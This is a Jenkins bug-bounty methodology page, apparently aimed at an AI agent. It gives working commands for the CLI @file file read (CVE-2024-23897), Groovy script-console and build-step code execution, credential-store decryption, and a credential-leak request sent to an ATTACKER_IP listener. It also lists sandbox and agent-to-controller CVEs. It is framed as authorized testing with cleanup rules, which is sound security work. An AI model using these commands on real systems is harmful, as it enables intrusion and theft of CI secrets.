---
technology: "Jenkins"
kind: bug-bounty-methodology
audience: ai-agent
version: 1.2
family: web-platforms
evidence: "3 evidence files (see ../internal coverage ledger)"
source: "field-mined from the vault's evidence pool; expanded to the FastAPI methodology standard 2026-12-02 with upstream-verified current-year advisories; supplement 1 2026-12-15: legacy pre-auth era (CVE-2018-1000861 + CVE-2019-1003029/-1003030 chain), @Grab compile-phase sandbox-bypass family (CVE-2019-1003000/-01/-02), git-client argument injection (CVE-2019-10392), CLI deserialization (CVE-2015-8103), build-log secret mining, Metasploit module rows — rewritten from aw-junaid/bug-bounty methodology (MIT; accessed 2026-12-15; facts verified against primary advisories), additions-only"
last-refresh: 2026-12-15
provenance: "field-mined from 3 engagements in the vault's evidence pool + upstream-verified 2026-11-12: jenkins.io security advisory 2024-01-24 (CVE-2024-23897: 2.441- and 2.426.2-and-earlier affected; @-file expansion disabled in 2.442/LTS 2.426.3/2.440.1), NVD CVE-2024-23897, Jenkins credential-decryption mechanics (master.key → SHA-256 → AES-128 → hudson.util.Secret → confidentiality key; AES-ECB legacy / AES-CBC modern formats) per public decryptor documentation. Tools with zero observed use (jenkins_offline_decrypt is observed-used; alternative decryptors named in prose only). Enrichment 2026-12-02 (expand to FastAPI standard): re-verified CVE-2024-23897 against jenkins.io advisory 2024-01-24 (SECURITY-3314, args4j expandAtFiles, system property hudson.cli.CLICommand.allowAtSyntax; companions CVE-2024-23898 CLI WebSocket hijacking SECURITY-3315, CVE-2024-23899 SECURITY-3319); Jenkins CLI docs (jnlpJars/jenkins-cli.jar; -webSocket default since 2.391, -http, -ssh modes); current-year advisories 2026-08-05 (CVE-2026-70426 SECURITY-3911 Critical Remoting/JEP-200 fallback-deserialization agent→controller RCE, core ≤2.575/LTS ≤2.568.1 fixed 2.576/2.568.2; CVE-2026-70427/70428 controller arbitrary file write; CVE-2026-70431/70432 multijob Script-Security bypass), 2026-06-24 (CVE-2026-57280/57281 SECURITY-3792/3793 script-security sandbox bypass ≤1402.v94c9ce464861 fixed 1402.1405.vc96e74964250; CVE-2026-57296 external-workspace-manager arbitrary file read ≤1.3.2 fixed 1.4.0; recurring credential-leak-via-form-validation class e.g. SECURITY-3762/3774), 2025-05-14 (CVE-2025-47884 SECURITY-3574 oidc-provider Critical; CVE-2025-47889 SECURITY-3481 wso2id-oauth auth bypass Critical, no fix). Placeholders RFC5737/example.com throughout. Supplement 1 2026-12-15: aw-junaid/bug-bounty methodology + cheatsheet deltas (MIT; accessed 2026-12-15) — eight legacy-era CVE IDs re-verified against GHSA/jenkins.io advisory records (source's version gates corrected where misstated); additions-only."
---

Companion page: [[jenkins|Jenkins overview]] — what the technology is and where you will meet it. Tool reference notes live in the separate tools vault; Appendix A names the relevant tools in prose.

# Jenkins Bug Bounty Methodology

**Scope:** the Jenkins controller and its trust surfaces — CLI, script console, registration/build permissions, credential store, `JENKINS_HOME` files, and the **agent↔controller boundary** — plus CI/CD pivots through pipelines. **Out of scope:** the git servers and cloud consoles Jenkins holds creds for (their units), generic Java deserialization gadget theory.

**Authorization:** presume written permission. Script-console and build-step execution is RCE on CI infrastructure that builds production — prefer read/demonstrate over destructive payloads; never decrypt credentials beyond proving the store is readable. Build-triggering on shared infrastructure can enqueue real production jobs — clean up any job you create.

**One sentence to keep in view:** *in Jenkins, "authenticated" says nothing about "authorized," and "authorized to configure a job" is almost always "authorized to run code on the controller."* The permission model is a matrix of fine-grained grants (`Overall/Read`, `Item/Configure`, `Item/Build`, `Agent/Connect`, `Overall/Administer`), and the gap between what a role *should* permit and what it *actually* permits — a build step here, a sandbox escape there, a credential-test endpoint over here — is where nearly every Jenkins finding lives.

## Where the money is (triage priority)

Work these in order on a fresh target. The first three columns are the controller's three trust boundaries; the severity column is what a program typically pays.

| Priority | Class | Typical Jenkins shape | Access needed | Typical severity |
|---|---|---|---|---|
| 1 | Unauth arbitrary file read → RCE | CVE-2024-23897 CLI `@file` expansion on ≤2.441 / LTS ≤2.426.2 | none | Critical |
| 2 | Weak/absent authorization strategy | "Logged-in users can do anything", anonymous read/build, open `/signup` | none → low | Critical |
| 3 | Script console reachable | `/script` as any admin-equivalent role = Groovy RCE + in-process credential decrypt | admin-equiv | Critical |
| 4 | Build-step / pipeline RCE | `Execute shell` / `Execute Windows batch` / inline `Jenkinsfile` as a configure-capable user | `Item/Configure`+`Build` | Critical |
| 5 | Script Security sandbox bypass | Pipeline sandbox ON but a known bypass (e.g. CVE-2026-57280/57281) escalates to controller code exec | `Item/Configure` | High–Critical |
| 6 | Credential-store disclosure | `credentials.xml` + `secrets/{master.key,hudson.util.Secret}` from file read, backup, or in-process decrypt | file read OR admin | Critical |
| 7 | Agent → controller boundary break | JEP-200 filter bypass (CVE-2026-70426), controller file write (CVE-2026-70427/28) from a connected agent | `Agent/Connect` or agent control | Critical |
| 8 | Credential leak via form-validation endpoints | `doCheck*`/`doTestConnection` with a stored credential ID, no permission check + GET (CSRF) → controller connects to your URL | `Overall/Read` | Medium–High |
| 9 | CI/CD pivot | Decrypted SCM/cloud/SSH creds → git servers, cloud consoles, agents, downstream (the real prize) | any of the above | Critical (chained) |
| 10 | Info disclosure / recon | version footer, `/whoAmI`, unauthenticated job/view listing, verbose stack traces | none | Low–Info |

Phases 1–2 build the map and take the free unauthenticated wins; Phases 3–5 are where the payouts concentrate; Phases 6–8 are the credential/boundary/pivot work that turns a controller compromise into the engagement.

## Decision tree (one screen)

1. Version footer ≤ 2.441 (LTS ≤ 2.426.2) → Phase 2 (unauth file read) FIRST — needs nothing else.
2. Registration open → Phase 3 (build-step RCE).
3. Any credentialed/admin access → Phase 4 (script console = everything).
4. Authenticated but low-priv (no `/script`, no build-from-UI) → Phase 7 (sandbox bypass / credential-leak endpoints).
5. File system or backup access → Phase 5 (offline vault decrypt).
6. You control, or can connect, an agent → Phase 8 (agent→controller).
7. Any of the above yields creds → Phase 6 (CI/CD pivot).

## Phase 1 — Fingerprinting

**Precondition:** HTTP(S) reachability to the controller (default 8080, sometimes behind a reverse proxy on 443). **Goal:** exact version (drives Phase 2), auth posture, and which channels are live.

```bash
nmap -sC -sV example.com           # 8080/tcp open http Jenkins; X-Jenkins: 2.441 header
curl -s http://example.com:8080/ | grep -i jenkins   # footer version + login / "Sign in / create an account"
```

Expected signal and what to record:

```bash
curl -sI http://example.com:8080/ | grep -iE 'x-jenkins|x-hudson|x-jenkins-session'
# X-Jenkins: 2.441            ← exact version, the Phase 2 gate
# X-Jenkins-Session: <uuid>   ← confirms a live controller (not a static mirror)
# X-Hudson: 1.395             ← legacy header, still emitted

curl -s -o /dev/null -w '%{http_code} %{url_effective}\n' -L http://example.com:8080/whoAmI/
# 200 with "Authenticated: false" / "anonymous" ← anonymous reach; a page body here = anonymous Overall/Read
```

Probe the channels, one request each:

| Path | What a non-404 tells you |
|---|---|
| `/login`, `/signup` | login present; `/signup` reachable = open registration candidate (Phase 3) |
| `/script` | 403→login = console exists but gated; 200 = catastrophic (Phase 4) |
| `/jnlpJars/jenkins-cli.jar` | the CLI channel is served — needed for Phase 2 and `-webSocket`/`-http` CLI |
| `/cli` | the HTTP CLI duplex endpoint (CVE-2024-23897 surface; also the CVE-2024-23898 WebSocket-hijack surface) |
| `/manage`, `/systemInfo`, `/computer/` | 200 = admin-equivalent session; `/computer/` lists agents (Phase 8 map) |
| `/asynchPeople/`, `/view/all/` | often anonymous-readable user/job listing — usernames for later cracking |

**Install flavor** (determines file paths you will read later), inferred from paths that surface in Phase 2/5: `/var/jenkins_home` (official Docker image), `/var/lib/jenkins` (package install), `%USERPROFILE%\.jenkins` or `C:\Program Files\Jenkins` (Windows service). Confirm from `/proc/self/environ` (`HOME=…`) once you have the file-read primitive.

**Evidence to capture:** the exact `X-Jenkins` version string, the `whoAmI` authentication state, and the status-code table above for `/script`, `/signup`, `/cli`, `/jnlpJars/jenkins-cli.jar`. These four decide which phase you run next and are the opening of any report.

## Phase 2 — Unauthenticated file read (CVE-2024-23897)

**Gate (verified, advisory 2024-01-24 / SECURITY-3314):** Jenkins **weekly ≤ 2.441, LTS ≤ 2.426.2**. Fixed in **2.442 / LTS 2.426.3 / 2.440.1**, which disable the CLI command parser's args4j `expandAtFiles` (`@file`) expansion. The fix is reversible by an administrator via the system property `hudson.cli.CLICommand.allowAtSyntax=true` — so a *patched* version footer is not a guarantee; if the version is >2.441 but the two commands below still leak, that property has been re-enabled and the finding stands.

**Mechanism:** args4j parses CLI arguments on the controller; an argument of the form `@/path` is replaced with that file's contents before the command runs. Users with `Overall/Read` read whole files; users **without** it read the first ~3 lines (the advisory's own stated bound). Grab the CLI jar *from the target* and expand files into arguments:

```bash
wget http://example.com:8080/jnlpJars/jenkins-cli.jar
java -jar jenkins-cli.jar -noCertificateCheck -s http://example.com:8080 help "@/etc/passwd"
# ERROR: Too many arguments: daemon:x:1:1:daemon...  ← first lines leak in the error

java -jar jenkins-cli.jar -noCertificateCheck -s http://example.com:8080 \
  connect-node "@/var/jenkins_home/users/users.xml"
# every line echoes back inside "No such agent <line> exists" errors — full-file read
```

Decision point — which command to use:
- **`help "@/path"`** leaks only the first couple of lines per call (the args4j usage error echoes them). Use it for *confirmation* (`/etc/passwd`) and for short files whose first lines are the payload (`secrets/master.key` is one line).
- **`connect-node "@/path"`** (and any command that echoes an agent/argument name back in an error) echoes **every** line of the file inside its `No such agent … exists` errors — use it for full-file reads once you have `Overall/Read`, or against any multi-line file.
- If the HTTP `-http`/default mode is blocked by a proxy, the CLI's default transport is `-webSocket` (since Jenkins 2.391); `-ssh` needs a key and is off by default. The file-read bug lives in the command parser, not the transport, so it works on whichever mode connects.

**Observed chain:** `/etc/passwd` (confirmation) → `/proc/self/environ` (reveals `HOME=/var/jenkins_home`) → `users/users.xml` (user→directory map: `jennifer_12108429903186576833`) → `users/<dir>/config.xml` (`<passwordHash>#jbcrypt:$2a$10$…`) → john/rockyou crack → login.

**Read order once you know `JENKINS_HOME`:** `users/users.xml`, `users/*/config.xml`, `config.xml` (instance config + authorization strategy), `credentials.xml`, `secrets/master.key`, `secrets/hudson.util.Secret` — the last three turn the file read into the offline vault (Phase 5).

**Companion CVEs in the same advisory (one line each):** CVE-2024-23898 (SECURITY-3315, High) is cross-site WebSocket hijacking against the CLI endpoint — relevant if a logged-in admin can be lured to an attacker page; CVE-2024-23899 (SECURITY-3319) is the Git server plugin variant of the file read. Both share the ≤2.441 / ≤2.426.2 gate.

**Evidence to capture:** the exact version string from Phase 1; both the `help` confirmation (`/etc/passwd` first line) and one `connect-node` full-file read (e.g. `users.xml`), with the command and its verbatim error output; the remediation line is "upgrade to 2.442 / LTS 2.426.3 / 2.440.1, which disable `@file` expansion; do not set `hudson.cli.CLICommand.allowAtSyntax`." Read only what proves the primitive — one secret file is proof; do not harvest the whole store on a bounty unless the program wants the chain demonstrated.

## Phase 3 — Registration → build-step execution

**Precondition:** `/signup` registers a user (gate: admin left "Jenkins' own user database" as the security realm **and** registration open) and the new user carries job/project **create** permissions. Observed: the user had "overall create, read, delete" but *not* build-from-UI — yet still reached RCE through the API trigger below.

1. Create a project; **Configure → Build Triggers → Trigger builds remotely** → set an authentication token (yours).
2. **Add build step → Execute shell / Execute Windows batch command** → `whoami` (or file-read commands: `type C:\Users\<u>\.jenkins\secrets\master.key`).
3. Get your API token (user → Configure → Add new Token) and trigger via API:

```bash
curl -X POST -u «user»:«api-token» \
  "http://example.com:8080/job/<project>/build?token=«trigger-token»"
# then read the build's console output via the UI or /job/<p>/<n>/consoleText
```

```bash
# retrieve the output (the console IS your shell when egress is blocked)
curl -s -u «user»:«api-token» \
  "http://example.com:8080/job/<project>/<build-number>/consoleText"
```

**Observed (Windows, egress-blocked):** no reverse shell possible — the build console output *was* the shell; everything (dir listings, `type` of secret files, PowerShell base64 staging) ran as batch commands with output read from the console page. Treat build-step RCE and script console as equivalent impact.

The misconfiguration is the **authorization strategy**, and it is worth stating as a config pair because it is the single most common critical-severity Jenkins finding:

```xml
<!-- VULNERABLE — config.xml: anyone, even anonymous, can do anything -->
<authorizationStrategy class="hudson.security.AuthorizationStrategy$Unsecured"/>
<!-- or the "logged-in users can do anything" strategy WITH anonymous read,
     combined with an open signup realm — any visitor becomes a configure-capable user -->
<useSecurity>true</useSecurity>
<authorizationStrategy class="hudson.security.FullControlOnceLoggedInAuthorizationStrategy">
  <denyAnonymousReadAccess>false</denyAnonymousReadAccess>
</authorizationStrategy>
```

```xml
<!-- SECURE — matrix/project-based least privilege; anonymous gets nothing;
     Item/Configure and Item/Build granted only to named build engineers -->
<authorizationStrategy class="hudson.security.ProjectMatrixAuthorizationStrategy">
  <permission>hudson.model.Hudson.Read:authenticated</permission>
  <permission>hudson.model.Item.Build:build-engineers</permission>
  <!-- no hudson.model.Item.Configure for self-registered users;
       no permissions at all for 'anonymous' -->
</authorizationStrategy>
<!-- and the signup surface closed: a realm without open self-registration -->
```

**Decision point:** if you can register but the new user has **no** `Item/Create`/`Configure`, you cannot reach a build step directly — pivot to Phase 7 (sandbox bypass needs `Item/Configure`; the credential-leak endpoints need only `Overall/Read`).

**Evidence to capture:** the exact permission matrix your account received (screenshot the `/me/configure` and the project's permission view, or the `config.xml` authorization block if readable); one `whoami` build with its `consoleText`; the project name and build number so you can delete the project and note the triggered build in the report. **Clean up:** delete the project you created.

## Phase 4 — Script console (Groovy)

**Precondition:** any credentialed access that reaches `/script` (admins; also many exploited versions hand it over). This is total compromise — the console runs arbitrary Groovy as the controller process and decrypts the vault in-process.

```groovy
println( "whoami".execute().text )                                   // RCE (Linux) / "cmd /c whoami".execute().text
println( hudson.util.Secret.decrypt("{AQAAABAAAAow…}") )             // decrypt one vault entry in-process
def creds = com.cloudbees.plugins.credentials.CredentialsProvider.lookupCredentials(
              com.cloudbees.plugins.credentials.common.StandardCredentials, jenkins.model.Jenkins.instance, null, null)
creds.each { println it.id + " : " + (it.properties) }               // enumerate the store
```

You can also drive the console over the API (same impact, scriptable, good for a tight PoC):

```bash
curl -s -u «user»:«api-token» --data-urlencode \
  'script=println "id".execute().text' \
  http://example.com:8080/scriptText
# output returns in the response body — single request, single command
```

**Observed (post-crack):** a stored SSH-key credential appeared as `{AQAAABAAAA…}`; `hudson.util.Secret.decrypt()` on `/script` printed the plaintext key → root SSH. The console also runs file ops (`new File("/var/jenkins_home/secrets/master.key").text`) — a one-stop shop for every other phase.

**Evidence to capture:** one `id`/`whoami` proving code execution as the controller user, and (if credential disclosure is in scope) the *fact* that one blob decrypted — report the credential **id** and type, not the plaintext secret, unless the program explicitly wants the value. `/scriptText` with a single read-only command is the cleanest PoC.

## Phase 5 — Credential store decryption (files you hold)

**Precondition:** you hold the files — from Phase 2 file read, a backup/rsync leak, a container escape, or any archive exposure. **Files:** `secrets/master.key`, `secrets/hudson.util.Secret`, `credentials.xml` (+ `jobs/*/config.xml` for inline `<password>{…}</password>` blobs).

**Mechanics (verified from public decryptor docs):** `master.key` is hashed (SHA-256) into an AES-128 key → decrypt `hudson.util.Secret` (AES-ECB legacy / AES-CBC with a `0x01` version byte modern) → its leading bytes (before the `::::MAGIC::::` marker) are the confidentiality key → decrypt `{AQAAABAAA…}` base64 blobs.

```bash
# offline, given the three files (observed path)
python3 jenkins_offline_decrypt.py master.key hudson.util.Secret credentials.xml
# → plaintext credentials

# grep-first over a leaked archive: find every encrypted blob before decrypting anything
grep -rE "\{[A-Za-z0-9=+/]{20,}\}" credentials.xml jobs/*/config.xml 2>/dev/null
# {AQAAABAAAAAQUNBJaKiUQNa…}  ← each match is one encrypted secret
```

**Observed workflow:** rsync'd `jenkins.tar.gz` → grep → `{AQAAABAAAAAQUNBJaKiUQNa…}` in `jobs/build/config.xml` → decrypt → GitLab password. The same archive holds `users/*/config.xml` bcrypt hashes as a bonus.

**Decision point — which path:** if you have `/script` (Phase 4), decrypt in-process (`hudson.util.Secret.decrypt`) — no files needed. If you have only files, decrypt offline. The two are different *findings*: offline decryption from a leaked backup is an **infrastructure** finding (the backup exposure) as much as a Jenkins one — report both the Jenkins root cause and the exposure that handed you the files.

**Evidence to capture:** which blobs decrypted, by **id** and credential type (username/password, SSH key, cloud key, secret text), and the access path. Do not dump plaintext secrets into the report body — a redacted sample (`gitlab-deploy : password = "REDACTED (12 chars, verified logs in)"`) proves the point. Never reuse the decrypted creds beyond what the engagement authorizes.

## Phase 6 — CI/CD pivot (what the creds unlock)

The vault's contents are the engagement. SCM credentials → gitea/gitlab units (clone private repos, abuse webhooks — a decrypted password logged into GitLab, whose repo webhook gave container RCE); cloud keys → cloud consoles; SSH keys → agents and hosts; pipeline definitions (`Jenkinsfile` in repos, `jobs/*/config.xml`) name downstream systems and often embed more secrets. On AD-integrated Windows controllers, the foothold user's domain rights are the next surface (observed: ForceChangePassword → GenericWrite → WriteOwner chain — ad-acl unit territory).

**Decision point — order the loot by blast radius:** cloud keys and SSH keys usually open the widest doors (whole environments); SCM creds open the *source* (more secrets, webhook RCE back into CI); `Jenkinsfile`s and `jobs/*/config.xml` are a map of the downstream estate. Pull the pipeline definitions first — they tell you which credential is worth which target before you spend a single authenticated request on a downstream unit.

**Evidence to capture:** for each pivoted credential, the Jenkins source (which blob, which job), the downstream system it authenticated to, and the single lowest-impact action that proves access (a `whoami`-equivalent, a repo list, an IAM `get-caller-identity`). Chain severity is the sum, but each hop needs its own one-line proof.

## Phase 7 — Low-privilege escalation on an authenticated instance

**Precondition:** you are authenticated but under-privileged — no `/script`, no build-from-UI — e.g. a self-registered user with only `Overall/Read`, or a `Item/Configure` user on a sandboxed Pipeline. Two current-year technique families turn that into controller code execution or credential theft.

### 7.1 Script Security sandbox bypass (`Item/Configure`)

Pipeline and other Groovy surfaces run in the **Script Security** sandbox; unsandboxed scripts need admin **script approval**. The live technique is that the sandbox has a steady cadence of bypasses — a `Item/Configure` user who can edit a Pipeline can smuggle code past the sandbox to run on the controller *without* approval:

- **CVE-2026-57280** (SECURITY-3792, High) — the sandbox did not check the implicit cast on typed for-loop elements, so constructors of arbitrary types ran unchecked on the controller. script-security **≤ 1402.v94c9ce464861**, fixed **1402.1405.vc96e74964250**.
- **CVE-2026-57281** (SECURITY-3793, High) — AST annotations with an `extensions` member make Groovy run a classpath script at compile time, outside the sandbox (advisory rates exploitation "very unlikely"). Same affected/fixed versions.
- **CVE-2026-70431 / CVE-2026-70432** (jenkins-multijob-plugin ≤ 669.v9d96a_d9c71b_0, fixed 677.v7ffc23d6a_4c2) — Groovy that bypasses Script Security, reachable by `Item/Create`/`Configure`, and a CSRF variant via a non-POST form-validation endpoint.

```groovy
// Sandbox-escape PoC shape (version-specific; confirm the plugin version first):
// a crafted Pipeline snippet that the sandbox fails to intercept runs on the controller.
// Demonstrate with a read-only effect — do NOT drop a shell on a shared controller:
node { echo "id".execute().text }   // prove execution context, then stop
```

**Decision point:** read the `script-security` plugin version from `/pluginManager/api/json?depth=1` (or the Update Center UI if you have `Overall/Read`); match it to the table. A sandboxed Pipeline on an *affected* version is a High–Critical finding without admin.

### 7.2 Credential leak via form-validation endpoints (`Overall/Read`)

The most *recurring* Jenkins class — nearly every advisory wave contains several — is plugins exposing `doCheck*` / `doTestConnection` / `doFillCredentialsIdItems` form-validation endpoints that (a) accept a stored **credential ID** as a parameter, (b) skip the permission check, and (c) accept **GET** (so they are CSRF-able). A user with only `Overall/Read` makes the controller connect to an **attacker-controlled URL** using the victim credential — and the credential leaks to the attacker's listener.

```bash
# Generic shape — a connection-test endpoint that takes a URL + a stored credential id:
curl -s -u «lowpriv-user»:«api-token» \
  "http://example.com:8080/job/<job>/descriptorByName/<plugin.Descriptor>/doTestConnection" \
  --data-urlencode "serverUrl=http://ATTACKER_IP:8000/" \
  --data-urlencode "credentialsId=<stored-cred-id>"
# the controller performs an outbound request to ATTACKER_IP carrying the credential
```

```bash
# catch it — a plain listener is the PoC; the Authorization/Basic header or token is the evidence
# (nc -lvnp 8000 on 198.51.100.0/24-authorized infra)
```

Verified instances of this exact shape in 2026 advisories: gitee (SECURITY-3762), ec2-fleet (SECURITY-3774 → AWS creds), scm-manager (SECURITY-3888), and many more; the 2025-05-14 wave had the vmanager-plugin variant (CVE-2025-47886/47887). Enumerate installed plugins, then grep their descriptors for `doTestConnection`/`doCheck`-style endpoints that name a credentials parameter.

**Decision point:** this needs no `Item/Configure` — only `Overall/Read` and a reachable listener. If anonymous has `Overall/Read` (very common), it is effectively unauthenticated. The leaked credential then feeds Phase 6.

**Evidence to capture:** the exact endpoint, the request (with the attacker URL and stored credential ID), and the captured outbound request on your listener showing the credential material (redact the value in the report; the captured `Authorization` header is proof). Note it is CSRF-able if GET is accepted — that raises severity because no victim account is needed beyond the autoplay of an admin's browser.

## Phase 8 — Agent → controller trust boundary

**Precondition:** you control an agent, can connect one (`Agent/Connect`), or can influence what an agent sends — e.g. a compromised build host, a self-hosted runner, or `Agent/Connect` handed to a low-priv role. Jenkins treats agents as **untrusted**: the **Agent → Controller Access Control** subsystem (JEP-200 class-deserialization filter + `FilePath`/remoting command filters) is the wall that stops an agent from reading controller secrets or running controller code. Current-year advisories are breaks in that wall:

- **CVE-2026-70426** (SECURITY-3911, **Critical**) — the JEP-200 class filter is skipped on a *fallback* deserialization path, so agents (or holders of `Agent/Connect`) can deserialize core-classpath classes on the controller → RCE. Jenkins core via Remoting **≤ 2.575 / LTS ≤ 2.568.1**, fixed **2.576 / LTS 2.568.2**. A workaround is published.
- **CVE-2026-70427** (SECURITY-3930, High) — tar/tar.gz extraction mishandles symlinks with effectively empty names, so agents write arbitrary files on the controller (an incomplete fix of SECURITY-3657).
- **CVE-2026-70428** (SECURITY-3927, High) — path traversal in file-parameter names lets `Item/Configure`/`Item/Build` users write arbitrary controller files.
- **CVE-2026-57296** (external-workspace-manager ≤ 1.3.2, fixed 1.4.0, High) — `exwsAllocate` does not reject `..`, so the workspace escapes the mount and `Item/Configure` users read controller files.

```bash
# Map the boundary first: list agents and whether Agent→Controller access control is enabled
curl -s -u «user»:«api-token» \
  "http://example.com:8080/computer/api/json?depth=1" | jq '.computer[].displayName'
# controller version gates the JEP-200 fallback bug:
curl -sI http://example.com:8080/ | grep -i x-jenkins   # X-Jenkins: 2.575 ← affected
```

```groovy
// From a controlled agent context, a boundary break lets you read controller-only state.
// PROVE the boundary is crossed with a read (e.g. the controller's JENKINS_HOME marker),
// not with a destructive write — arbitrary-write CVEs are demonstrated by writing a
// benign marker file to a path an agent should never reach, then reading it back.
```

**Config pair — the boundary itself:**

```
# VULNERABLE — "Agent → Controller Access Control" disabled (admins turn it off to
# make a flaky plugin work): agents can run FilePath operations on the controller
# filesystem and deserialize freely → controller RCE/secret read from any build host.

# SECURE — enabled (the default): agent requests to touch controller files or run
# controller-side code are filtered; new rules are added via the admin UI only when a
# specific plugin needs them, never by disabling the subsystem wholesale.
```

**Decision point:** check the controller version against the CVE-2026-70426 gate *and* whether Agent→Controller Access Control is enabled (`/manage` → "Agent ↔ Controller Security" if you can reach it). An affected version plus any agent influence is Critical. If you cannot connect an agent and the subsystem is on and patched, this boundary is closed — record that and move on.

**Evidence to capture:** the controller version, the agent context you control, and a single read of a controller-only resource (or a benign marker-file write-then-read for the write CVEs). Agent-side RCE that pivots to the controller is the headline; name the exact CVE and the Remoting/core version.

## Disclosure notes

- **CVE-2024-23897 claims:** cite the exact version and both evidence commands; the advisory's fix (disabling `@file` expansion in 2.442 / LTS 2.426.3 / 2.440.1) is the remediation line, and add "verify `hudson.cli.CLICommand.allowAtSyntax` is not set" since the fix is reversible.
- **Registration + build-step RCE:** the misconfig is *open registration combined with job-create (or any configure-capable permission)*; report the permission matrix you actually had and the authorization-strategy config pair.
- **Credential store:** report which blobs decrypted and through which access path (in-process console vs offline files) — offline decryption from a leaked backup is an *infrastructure* finding (the backup exposure) as much as a Jenkins one.
- **Sandbox bypass / credential-leak endpoints:** name the plugin and version from `/pluginManager/api/json`; for the credential-leak class, the captured outbound request is the proof and the GET-acceptance is the CSRF multiplier.
- **Agent→controller:** report the controller/Remoting version and whether the access-control subsystem was disabled; a disabled subsystem is itself a finding even on a patched version.
- **Build artifacts:** delete projects you created, note triggered build numbers.

## Noise and scope discipline (what NOT to do at volume)

- **Never flood the CLI file-read.** One `help` confirmation and one `connect-node` full read prove CVE-2024-23897; iterating it across hundreds of paths is noisy and unnecessary — you already know `JENKINS_HOME` from `/proc/self/environ`.
- **Do not trigger builds in a loop.** Each build you enqueue may run a *real production job* on shared infrastructure. One build with `whoami` is the PoC. Delete the project.
- **Do not brute-force login or crack hashes against the live service.** Crack `#jbcrypt` hashes **offline**; a handful of login attempts to confirm a cracked password is the limit.
- **Credential-leak endpoints point at YOUR listener only.** Use authorized infrastructure (`198.51.100.0/24`, `ATTACKER_IP`); never aim a `doTestConnection` at a third party.
- **Prove, don't pillage.** Read one secret file, decrypt one blob, write one benign marker. Mass-dumping the credential store or the whole `JENKINS_HOME` is exfiltration, not evidence.
- **Agent→controller writes are demonstrated with benign markers**, never by overwriting controller binaries or config.

## CVE quick table (verified, current-year weighted)

Older-than-a-year CVEs appear only where they define a still-live technique (CVE-2024-23897 is the anchor of Phase 2 because many instances remain ≤2.441). Everything else is 2025–2026. Confirm the plugin/core version on the target before claiming a row.

| Component | CVE | Class / technique | Affected | Fixed |
|---|---|---|---|---|
| Jenkins core (CLI) | CVE-2024-23897 | Unauth arbitrary file read via args4j `@file` expansion → RCE chains | weekly ≤2.441, LTS ≤2.426.2 | 2.442 / 2.426.3 / 2.440.1 |
| Jenkins core (CLI) | CVE-2024-23898 | Cross-site WebSocket hijacking on the CLI endpoint (High) | ≤2.441 / ≤2.426.2 | 2.442 / 2.426.3 / 2.440.1 |
| Jenkins core (Remoting) | CVE-2026-70426 | **Critical** agent→controller: JEP-200 class filter skipped on fallback deserialization → controller RCE | core ≤2.575, LTS ≤2.568.1 | 2.576 / 2.568.2 |
| Jenkins core | CVE-2026-70427 | Agent→controller arbitrary file write via empty-name symlink in tar extraction | core ≤2.575, LTS ≤2.568.1 | 2.576 / 2.568.2 |
| Jenkins core | CVE-2026-70428 | Controller arbitrary file write via path traversal in file-parameter names (`Item/Configure`,`Build`) | core ≤2.575, LTS ≤2.568.1 | 2.576 / 2.568.2 |
| script-security | CVE-2026-57280 | Sandbox bypass (implicit cast on typed for-loop elements) → controller code exec | ≤1402.v94c9ce464861 | 1402.1405.vc96e74964250 |
| script-security | CVE-2026-57281 | Sandbox bypass via AST `extensions` member at compile time | ≤1402.v94c9ce464861 | 1402.1405.vc96e74964250 |
| jenkins-multijob-plugin | CVE-2026-70431 | Groovy bypasses Script Security → controller code exec (`Item/Create`,`Configure`) | ≤669.v9d96a_d9c71b_0 | 677.v7ffc23d6a_4c2 |
| external-workspace-manager | CVE-2026-57296 | Arbitrary controller file read via `..` in `exwsAllocate` (`Item/Configure`) | ≤1.3.2 | 1.4.0 |
| oidc-provider | CVE-2025-47884 | **Critical** build ID-token impersonation via env-var override | ≤96.vee8ed882ec4d | 111.v29fd614b_3617 |
| wso2id-oauth | CVE-2025-47889 | **Critical** auth bypass: claims accepted unvalidated → login as any user | ≤1.0 | **no fix** |
| gitee / ec2-fleet / scm-manager / … | SECURITY-3762/3774/3888 (2026-06-24, 2026-08-05) | Recurring credential-leak class: `doTestConnection`/`doCheck*` with stored credential ID, no permission check + GET (CSRF) | per plugin | per plugin |

## Coverage closeout — falsifiable claims

Know when you are done and be able to defend it. Frame coverage as claims you *tried to disprove* and could not — a claim you attacked and could not break is evidence; a checklist you ticked is not. Record the method, the payload, the result, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| The CLI leaks files unauthenticated | version >2.441 / >2.426.2 **and** both `help`/`connect-node` `@file` reads fail (fix in place, `allowAtSyntax` unset) |
| An anonymous or self-registered user reaches code execution | `/signup` closed or the new user has no `Item/Configure`/`Build`, no `/script`, and the authorization strategy grants anonymous nothing |
| `/script` is reachable by a non-admin | `/script` 403s for every role below `Overall/Administer` |
| The credential store is recoverable | no file-read primitive, no `/script`, no backup/archive exposure yields `master.key`+`hudson.util.Secret`+`credentials.xml` |
| A sandboxed Pipeline escalates to controller code exec | `script-security` is patched past the 7.1 rows and no other Groovy surface bypasses approval |
| A low-priv user leaks a stored credential | every `doTestConnection`/`doCheck*` endpoint enforces a permission check and rejects GET |
| An agent can touch controller state | controller/Remoting patched past CVE-2026-70426/70427/70428 **and** Agent→Controller Access Control enabled |

The claim you can rarely close from outside: whether a *patched* version footer reflects the running code — a reverse-proxied or air-gapped controller may misreport, and `allowAtSyntax` can re-enable a fixed bug. Name version verification as a requirement on the operator, not a property you proved.

## CTF vs. bug bounty

- **CTF:** the box is the goal. Chain fast — unauth file read → crack a hash → `/script` → root SSH is the canonical Jenkins CTF line, and destructive proof (reverse shells, dropping files) is fine because the target is disposable. Grab the flag from `JENKINS_HOME` or an agent and move on.
- **Bug bounty / authorized assessment:** the controller is *production CI that builds the customer's software*. The finding is the misconfiguration or CVE, not the depth of your foothold. One `whoami`, one decrypted credential **id**, one benign marker file — then stop and report. Clean up every project, note every build number, never reuse a decrypted credential against a downstream unit beyond what the rules of engagement authorize, and frame credential/backup exposure as an infrastructure finding alongside the Jenkins one. The pivot (Phase 6) is reportable as *impact* without actually pillaging each downstream system — demonstrate access with the lowest-impact proof and describe the blast radius.

## Appendix A — Tool mapping (prose)

- **jenkins-cli.jar** (served by the controller at `/jnlpJars/`) — the CVE-2024-23897 channel: `help "@/path"`, `connect-node "@/path"`, `-noCertificateCheck -s URL`; default transport `-webSocket` (since 2.391), `-http` and `-ssh` selectable.
- **curl** — API build triggering with user API token + job trigger token; `consoleText`/`scriptText` retrieval; the `doTestConnection` credential-leak probes; `/computer/api/json` and `/pluginManager/api/json` enumeration.
